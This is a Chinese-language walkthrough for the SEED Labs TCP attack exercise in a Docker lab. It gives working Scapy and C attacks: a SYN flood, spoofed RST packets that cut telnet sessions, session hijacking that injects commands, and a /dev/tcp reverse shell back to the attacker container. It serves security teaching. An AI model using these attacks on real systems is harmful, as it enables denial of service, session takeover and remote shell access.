# SEED TCP/IP 攻击实验 — 逐步操作指南

> **环境**:SEED Ubuntu 20.04 VM(x86),登录用户 `seed`(口令 `dees`)。
> 本实验需要 **4 个容器 + 若干终端窗口**;凡标 `【VM 终端】` 的命令在虚拟机里执行,标 `【attacker】`、`【Victim】` 等的命令先在 VM 上用 `docksh` 进入对应容器再执行。
>
> **拓扑**(全部在虚拟机内部,由 Docker 搭建):
>
> | 主机 | IP | 角色 |
> |---|---|---|
> | attacker | 10.9.0.1 | 攻击机(host 模式,可嗅探全部容器流量) |
> | Victim | 10.9.0.5 | **受害服务器**(telnet 服务,privileged,已关闭 SYN cookie) |
> | User1 | 10.9.0.6 | 客户端(用于建立 telnet 会话) |
> | User2 | 10.9.0.7 | 备用客户端(测试泛洪成功率时用"干净"客户端) |
>
> 容器内都有 `seed` 帐户,口令 `dees`。

---

## 0 实验前准备

### 0.1 需要下载/配置的内容(未配置项)

本实验**不需要安装新软件**:SEED Ubuntu 20.04 VM 已预装 Docker、docker-compose(带 `dcbuild`/`dcup`/`dcdown`/`dockps`/`docksh` 别名)、Python3 + Scapy、gcc、Wireshark/tcpdump。唯一需要准备的是本实验专用的容器环境包 **Labsetup.zip**(与缓冲区溢出实验的 Labsetup 不是同一个包,不能混用)。

1. 在 VM 的浏览器中打开实验页面:
   `https://seedsecuritylabs.org/Labs_20.04/Networking/TCP_Attacks/`
   下载 **Labsetup.zip**(通常保存在 `~/Downloads`)。
2. 解压到一个单独的目录(避免与之前实验的 `~/Labsetup` 混淆):

```bash
mkdir -p ~/tcp-lab && cd ~/tcp-lab
unzip ~/Downloads/Labsetup.zip
cd Labsetup
ls
```

预期结果:`ls` 能看到 `docker-compose.yml`、`Dockerfile`、`volumes/`;`ls volumes` 能看到 `synflood.py`、`synflood.c` 等文件。

> 如果 `unzip` 报错找不到文件,先用 `ls ~/Downloads | grep -i labsetup` 确认压缩包的实际位置和文件名。

### 0.2 启动容器

【VM 终端 1】(这个窗口要一直开着,`dcup` 是前台运行,按 Ctrl-C 会停掉所有容器):

```bash
cd ~/tcp-lab/Labsetup
dcbuild          # 首次运行需要构建/拉取镜像,几分钟
dcup             # 启动 4 个容器
```

预期结果:`dcup` 输出各容器的启动日志并停在前台;**不要关闭或 Ctrl-C 这个窗口**。

【VM 终端 2】确认容器都在运行:

```bash
dockps
```

预期结果(ID 每次不同,名字固定):

```
b1004832e275  seed-attacker
0af4ea7a3e2e  victim
9652715c8e0a  user1
1a2b3c4d5e6f  user2
```

> 容器名以 `dockps` 实际输出为准:本机实测为 `seed-attacker`(10.9.0.1)、`victim`(10.9.0.5)、`user1`(10.9.0.6)、`user2`(10.9.0.7);若你的包显示 `hostA`、`hostB`、`hostC` 或 `Victim`、`User1`、`User2`,按 IP 对应即可。

> 若 `dcup` 报 `Address already in use`(以前实验的旧容器/网络占用了 10.9.0.0/24):先到旧实验目录执行 `dcdown`,再执行 `docker rm -f $(docker ps -aq)`,然后 `docker network ls` 找到旧的 `net-10.9.0.0` 并 `docker network rm`,最后回到本目录重新 `dcup`(容器 ID 和 IP 会重新分配,要重新记录)。

### 0.3 进入各容器并核对环境

【VM 终端 2】用 `dockps` 显示的 ID 前几位进入容器(以下用示例 ID):

```bash
docksh b100      # seed-attacker(攻击机)
docksh 0af4      # victim(受害服务器)
docksh 9652      # user1(客户端)
```

在各容器内核对:

【Victim】

```bash
ip addr show eth0            # 应显示 10.9.0.5
ss -ltn | grep :23           # 应看到 0.0.0.0:23 LISTEN(telnet 服务已就绪)
sysctl -a | grep syncookies  # 预期 net.ipv4.tcp_syncookies = 0
sysctl net.ipv4.tcp_max_syn_backlog   # 预期 128(按内存大小,可能更大)
```

【User1】

```bash
ip addr show eth0            # 10.9.0.6
id seed                      # 确认 seed 帐户存在
```

【attacker】

```bash
ip addr | grep 10.9.0         # 应能看到 10.9.0.1(宿主机网桥地址)
ls /volumes                   # 应看到 synflood.py、synflood.c 等共享文件
python3 -c "import scapy; print(scapy.__version__)"   # Scapy 可用
```

> `volumes/` 是 VM 与本实验容器共享的目录:`~/tcp-lab/Labsetup/volumes`(VM)↔ `/volumes`(容器)。**所有攻击脚本都在 VM 里编辑,然后到容器里运行**,这是本实验最方便的写法。

【截图】容器启动、`dockps` 列表、各容器 IP 核对。

---

## 1 任务 1:SYN 泛洪攻击(DoS)

目标:用伪造源 IP 的 SYN 包占满 Victim(10.9.0.5)的半开连接队列,使正常客户端无法建立 telnet 连接。

### 1.1 观察队列基线

【Victim】

```bash
sysctl net.ipv4.tcp_max_syn_backlog
ss -n state syn-recv sport = :23 | wc -l
```

预期结果:`tcp_max_syn_backlog` 按内存大小而定(本机实测 **512**;讲义示例为 128),`SYN_RECV` 计数应为 `0`(若显示 1~2 个,是残留的半开连接,过一两分钟会自行超时,不影响实验)。

> 说明:队列容量的约 1/4 被内核保留给"已证明可达"的客户端(Note A),所以 512 的队列实际约 384 个槽给陌生客户端;调成 80 时约 60 个。

### 1.2 任务 1.1:用 Python 发起攻击

> 如果你的 Labsetup 里**没有 synflood.py**(部分新版实验包只带 C 版),在共享目录里自己新建一个 `synflood.py`:

```python
#!/usr/bin/env python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip = IP(dst="10.9.0.5")          # 目标:victim
tcp = TCP(dport=23, flags='S')   # 目标端口:telnet
pkt = ip / tcp

while True:
    pkt[IP].src = str(IPv4Address(getrandbits(32)))   # 随机源 IP
    pkt[TCP].sport = getrandbits(16)                  # 随机源端口
    pkt[TCP].seq = getrandbits(32)                    # 随机序列号
    send(pkt, verbose=0)
```

已有 `synflood.py` 的话,只需把两个占位符补全:

```python
ip = IP(dst="10.9.0.5")          # 目标:victim
tcp = TCP(dport=23, flags='S')   # 目标端口:telnet
```

【attacker】启动攻击并保持运行:

```bash
python3 /volumes/synflood.py
```

> 若 attacker 容器里没有 Scapy(`python3 -c "import scapy"` 报错),可以直接在 **VM** 上跑:`sudo python3 ~/tcp-lab/Labsetup/volumes/synflood.py`(发包需要 root;attacker 容器是 host 模式,与 VM 同一网络命名空间,效果一样)。

预期结果:无输出(程序在无限循环发包);此时【victim】执行:

```bash
ss -n state syn-recv sport = :23 | wc -l
```

应看到计数快速上涨,接近队列容量(512 的队列约 350~384;若已调成 80 则约 60)。

【User1】尝试连接受害服务器:

```bash
telnet 10.9.0.5
```

预期结果:**连接一直停住/超时,无法登录**(攻击成功)。若要退出卡住的 telnet,按 `Ctrl-]` 再输入 `quit`。

> **为什么第一次可能失败?**(翻车点 1)如果 User1 在攻击开始前已经成功连过 Victim,内核会把它记为"proven destination",它会占用保留槽位并在攻击期间仍能连上。到【Victim】执行:
>
> ```bash
> ip tcp_metrics show        # 会看到 10.9.0.6 age ... 之类的缓存项
> ip tcp_metrics flush       # 清除"免疫"缓存
> ```
>
> 然后在 User1 重新 `telnet 10.9.0.5`,应连不上。

提高成功率(讲义要求尝试并回答"要开几个实例"):

1. 【Victim】把队列调小:

```bash
sysctl -w net.ipv4.tcp_max_syn_backlog=80
```

2. 【attacker】再开 2~3 个攻击进程(每个终端一个,或在 shell 里放后台):

```bash
python3 /volumes/synflood.py &
python3 /volumes/synflood.py &
python3 /volumes/synflood.py &
```

3. 再从【User2】(没用过的"干净"客户端)执行 `telnet 10.9.0.5`,预期连不上。

预期结果:`ss ... | wc -l` 稳定在 ~60(80 的 3/4),telnet 持续失败。记录你实际开了几个实例、成功率如何——报告里要回答讲义的问题。

【截图】攻击时 Victim 的 SYN_RECV 计数、telnet 卡住/超时。

### 1.3 任务 1.2:用 C 程序发起攻击

【VM 终端】编译(编译在 VM 上做,二进制放进共享目录):

```bash
cd ~/tcp-lab/Labsetup/volumes
gcc -o synflood synflood.c
ls -l synflood
```

【Victim】把队列恢复原值(用 1.1 记录的值,常见是 128):

```bash
sysctl -w net.ipv4.tcp_max_syn_backlog=128
```

【attacker】运行 C 版攻击:

```bash
/volumes/synflood 10.9.0.5 23
```

预期结果:几乎瞬间把队列打满;`ss -n state syn-recv sport = :23 | wc -l` 迅速达到容量上限,正常 telnet 直接连不上。C 版只用单进程就比 Python 多进程更快、更稳定——报告里要比较两者差异并解释原因(发包速率、Python 解释器开销、逐包构造与系统调用开销)。

【截图】C 版攻击时的队列计数与 telnet 失败。

### 1.4 任务 1.3:开启 SYN Cookie 后再攻击

【Victim】

```bash
sysctl -w net.ipv4.tcp_syncookies=1
sysctl net.ipv4.tcp_syncookies        # 应为 1
```

【attacker】再次运行 C 版攻击(或 Python 多实例)。

【Victim】

```bash
ss -n state syn-recv sport = :23 | wc -l
```

【User1 / User2】

```bash
telnet 10.9.0.5
```

预期结果:即使攻击仍在进行,**SYN_RECV 计数也不会堆满**(接近 0),telnet 仍能正常登录。原因是 SYN cookie 不再为每个半开连接分配队列槽位,而是把状态编码进 SYN+ACK 的序列号里,收到 ACK 后再重建连接。对比关闭 cookie 时的现象并记录。

完成后恢复现场:

```bash
# Victim
sysctl -w net.ipv4.tcp_syncookies=0
sysctl -w net.ipv4.tcp_max_syn_backlog=128
ip tcp_metrics flush
# attacker: Ctrl-C 结束所有 synflood 进程;User1 登出 telnet
```

【截图】cookie 开启前后队列计数对比、攻击中仍能 telnet 登录。

---

## 2 任务 2:TCP RST 攻击(切断 telnet 连接)

目标:伪造 RST 包,切断 User1(10.9.0.6)与 Victim(10.9.0.5)之间已建立的 telnet 连接。

### 2.1 建立被攻击的会话

【User1】

```bash
telnet 10.9.0.5
```

用 `seed` / `dees` 登录,进入 shell 后**保持连接不要退出**。

### 2.2 抓包,获取四元组和序列号

【attacker】(host 模式,能抓到容器间流量):

```bash
tcpdump -i any -n -S 'tcp and host 10.9.0.5 and host 10.9.0.6'
```

回到【User1】敲一下回车(产生一个数据包),观察 tcpdump 输出,记录:

- User1 的**源端口**(客户端端口,如 54321)→ 脚本里的 `sport`
- 服务器端口 `23` → `dport`
- **Victim→User1 报文的 ack 字段**(= 服务器期望的下一字节序号)→ RST 的 `seq`

> 也可以直接在 VM 上用 Wireshark 抓 Docker 网桥接口(如 `br-xxxx`),过滤 `ip.addr==10.9.0.5 && ip.addr==10.9.0.6 && tcp.port==23`,看"Next sequence number / Acknowledgment number"两列。

### 2.3 编写并发送 RST 包

【VM 终端】创建 `~/tcp-lab/Labsetup/volumes/rst.py`:

```python
#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.6", dst="10.9.0.5")
tcp = TCP(sport=54321, dport=23, flags="R", seq=2000)
pkt = ip / tcp
ls(pkt)
send(pkt, verbose=0)
```

把示例值换成你抓到的真实值(**把数字全部替换掉,不要保留示例值**):

- `sport` = User1 的临时端口
- `seq` = Victim→User1 报文的 ack 字段(服务器期望的下一个字节)
- `flags="R"` 表示 RST

【attacker】发送:

```bash
python3 /volumes/rst.py
```

预期结果:**User1 的 telnet 立刻显示 "Connection closed by foreign host." 并退出**(或连接断开),Victim 侧连接消失。RST 的序列号必须落在服务器的接收窗口内,所以要用刚抓到的新鲜序列号;如果没反应,重新抓包、确认之后 User1 没有再发送数据,再试一次。

【截图】User1 被断开的提示 + 抓到的报文序列号。

### 2.4 (可选)自动 RST

讲义鼓励写"嗅探 + 伪造"的自动攻击。思路:嗅探 User1→Victim 的任意报文,用一个 RST 回应,`seq` 取该报文的 Next sequence number。先确认接口名:

```bash
# attacker
ip link        # 找到 Docker 网桥接口,如 br-3f2a1c9d0e7b
```

脚本示例(`rst_auto.py`):

```python
#!/usr/bin/env python3
from scapy.all import *

IFACE = "br-3f2a1c9d0e7b"   # 换成 ip link 里看到的网桥名

def handler(pkt):
    if TCP in pkt and pkt[IP].src == "10.9.0.6" and pkt[IP].dst == "10.9.0.5":
        ip = IP(src=pkt[IP].src, dst=pkt[IP].dst)
        tcp = TCP(sport=pkt[TCP].sport, dport=pkt[TCP].dport,
                  flags="R", seq=pkt[TCP].seq + len(pkt[TCP].payload))
        send(ip / tcp, verbose=0)

sniff(iface=IFACE, filter="tcp and host 10.9.0.5 and host 10.9.0.6",
      prn=handler, store=0)
```

预期结果:User1 在 telnet 里随意敲一个字符,连接随即被 RST 切断。

---

## 3 任务 3:TCP 会话劫持(注入命令)

目标:在 User1 与 Victim 已建立的 telnet 会话中注入命令,让服务器 Victim 执行。

### 3.1 建立会话并抓包

【User1】重新 `telnet 10.9.0.5`,用 seed/dees 登录,**保持空闲**。

【attacker】启动抓包:

```bash
tcpdump -i any -n -S 'tcp and host 10.9.0.5 and host 10.9.0.6'
```

【User1】敲一下回车;记录最近一个 **User1→Victim** 报文的:

- `sport`(客户端端口)、`dport=23`
- `seq` 和载荷长度 → 相加得到 **Next sequence number**(也可以直接用 Victim→User1 报文的 ack 字段,两者应一致)
- `ack` 字段(User1 期望的下一个字节)= 注入包的 `ack`

### 3.2 注入命令

【VM 终端】创建 `~/tcp-lab/Labsetup/volumes/hijack.py`:

```python
#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.6", dst="10.9.0.5")
tcp = TCP(sport=54321, dport=23, flags="PA", seq=2000, ack=3000)
data = "touch /tmp/hijacked\n"
pkt = ip / tcp / data
ls(pkt)
send(pkt, verbose=0)
```

参数含义(**换成你抓到的值**):

- `seq` = User1→Victim 报文的 Next sequence number(= 服务器期望的下一个字节)
- `ack` = 该报文的 ack 字段(= 服务器的下一个字节)
- `flags="PA"` = PSH + ACK,表示携带数据
- `data` 末尾的 `\n` 相当于回车,让远端 shell 执行该命令

【attacker】在 User1 空闲时发送:

```bash
python3 /volumes/hijack.py
```

【Victim】验证命令确实在服务器上执行:

```bash
ls -l /tmp/hijacked
```

预期结果:`/tmp/hijacked` 存在,所有者是 seed;而 User1 的 telnet 窗口里**看不到这条命令**(注入绕过了客户端)。注意注入后会话的序列号已错位,User1 继续敲键可能显示错乱,这属正常;本任务完成。

【截图】Victim 上的 `/tmp/hijacked` + 注入脚本。

### 3.3 (可选)自动劫持

用 Scapy 嗅探 User1→Victim 的下一个数据包,取 `seq + len(payload)` 与 `ack` 自动注入(`hijack_auto.py`):

```python
#!/usr/bin/env python3
from scapy.all import *

IFACE = "br-3f2a1c9d0e7b"   # 换成 ip link 中的网桥名
CMD = "touch /tmp/hijacked-auto\n"

def handler(pkt):
    if TCP in pkt and pkt[IP].src == "10.9.0.6" and pkt[IP].dst == "10.9.0.5" \
       and len(pkt[TCP].payload) > 0:
        ip = IP(src="10.9.0.6", dst="10.9.0.5")
        tcp = TCP(sport=pkt[TCP].sport, dport=23, flags="PA",
                  seq=pkt[TCP].seq + len(pkt[TCP].payload), ack=pkt[TCP].ack)
        send(ip / tcp / CMD, verbose=0)
        return True
    return False

sniff(iface=IFACE, filter="tcp and host 10.9.0.5 and host 10.9.0.6",
      prn=handler, stop_filter=lambda p: handler(p))
```

> 更稳妥的写法是在第一个匹配包上只发一次;可在 User1 敲回车触发。

---

## 4 任务 4:用会话劫持建立反向 shell

目标:劫持 telnet 会话,让 Victim(10.9.0.5)主动连回 attacker(10.9.0.1)的 9090 端口,得到一个可交互的 shell。

### 4.1 在攻击机上开监听

【attacker】新终端:

```bash
nc -lnv 9090
```

预期结果:`Listening on 0.0.0.0 9090`(或类似提示),窗口等待连接。

### 4.2 建立会话、抓包

【User1】`telnet 10.9.0.5`,seed/dees 登录,保持空闲。

【attacker】按任务 3 的方法抓包,取得 User1→Victim 数据报文的 `sport`、`seq + len`、`ack`。

### 4.3 注入反向 shell 命令

【VM 终端】把 `hijack.py` 复制为 `reverseshell.py`,只改 `data`:

```python
data = "/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\n"
```

其余字段(IP、端口、seq、ack)与任务 3 相同(需要重新抓包,因为序列号已经变化)。

【attacker】在 User1 空闲时运行脚本:

```bash
python3 /volumes/reverseshell.py
```

预期结果:另一个监听窗口(nc)显示:

```
Connection received on 10.9.0.5 49382
```

并出现 shell 提示符。在 nc 窗口里输入:

```bash
id
hostname
pwd
```

预期结果:`id` 显示 `uid=... (seed)`(说明 shell 运行在受害服务器 Victim 上),`hostname` 为 Victim 容器 ID。

【截图】nc 收到连接 + `id`/`hostname` 输出 + 注入脚本。

> 若没有收到连接:(1) 确认 `bash -i` 行末尾的 `\n` 真的带上;(2) 确认注入时 User1 没在敲键、seq/ack 是新抓的;(3) 若登录 shell 不是 bash,把命令包一层:`bash -c "bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1"`(外层引号里的内容作为一条命令执行)。

### 4.4 收尾

```bash
# nc 窗口
exit
# User1 的 telnet:强制退出
Ctrl-] 然后 quit
```

---

## 5 实验收尾与提交

```bash
# VM 终端:确认没有残留攻击进程(attacker 容器内)
pkill -f synflood.py; pkill synflood
# 关闭容器(在 ~/tcp-lab/Labsetup 下)
dcdown
```

提交要求(讲义第 7 节):带截图的详细报告,描述你做了什么、观察到什么,对有趣/意外的现象给出解释,**重要代码段要附解释**(只贴代码不解释不给分)。建议截图清单:

1. `dockps` + 各容器 IP;
2. 任务 1:攻击时 Victim 的 `SYN_RECV` 计数、telnet 失败/成功对比、cookie 开关前后对比;
3. 任务 2:抓到的 seq/ack、RST 发送脚本、User1 显示 "Connection closed by foreign host.";
4. 任务 3:注入脚本、Victim 上 `/tmp/hijacked` 的验证;
5. 任务 4:nc 监听、收到连接、`id`/`hostname` 证明 shell 在 Victim。

命名沿用课程惯例:`lab12_doc_学号_姓名.pdf`、`lab12_code_学号_姓名.zip`(代码放 `volumes/` 下的 `synflood.py`、`rst.py`、`hijack.py`、`reverseshell.py` 等)。

---

## 6 常见问题(踩坑速查)

| 现象 | 原因 / 处理 |
|---|---|
| `dcup` 报 `Address already in use` | 旧实验容器或 `net-10.9.0.0` 网络还占着:旧目录 `dcdown` → `docker rm -f $(docker ps -aq)` → `docker network rm <旧网络>` → 重新 `dcup`;ID/IP 会变,重新 `dockps` |
| `dockps` 里没有容器 | `dcup` 窗口被 Ctrl-C 了,或没在 `~/tcp-lab/Labsetup` 目录下执行;重新 `dcup` |
| `sysctl -w` 报 `Read-only file system` | 该容器没有 privileged;必须在 **Victim**(受害服务器)里改,不要在其他容器改 |
| 泛洪时 `SYN_RECV` 一直是 0 | 目标 IP/端口填错(应为 10.9.0.5:23);或 SYN cookie 开着(`sysctl net.ipv4.tcp_syncookies` 应为 0) |
| telnet 在攻击中仍能连上 | User1 是"proven destination":在 **Victim** 执行 `ip tcp_metrics flush` 再测;或换用从未连过的 User2 |
| Python 泛洪效果差 | 正常现象:解释器逐包构造太慢,开多个实例或改用 C 版;报告里要解释差异 |
| RST 发了没反应 | `seq` 不在接收窗口内:重新抓包,保证 User1 之后没再发数据;确认 `sport` 是 User1 的端口、`dst=10.9.0.5`、`dport=23` |
| 会话劫持注入不生效 | `seq` 不是"下一个期望字节":用 User1→Victim 报文的 Next sequence number(或 Victim→User1 报文的 ack);确认注入瞬间 User1 空闲 |
| 反向 shell 没回连 | `\n` 没带;或 shell 不是 bash,改用 `bash -c "..."` 包裹;确认 `nc -lnv 9090` 还在监听 |
| attacker 容器抓不到包 | attacker 必须处于 host 模式(本实验 compose 已配置);`tcpdump -i any` 或 `ip link` 选网桥接口 |
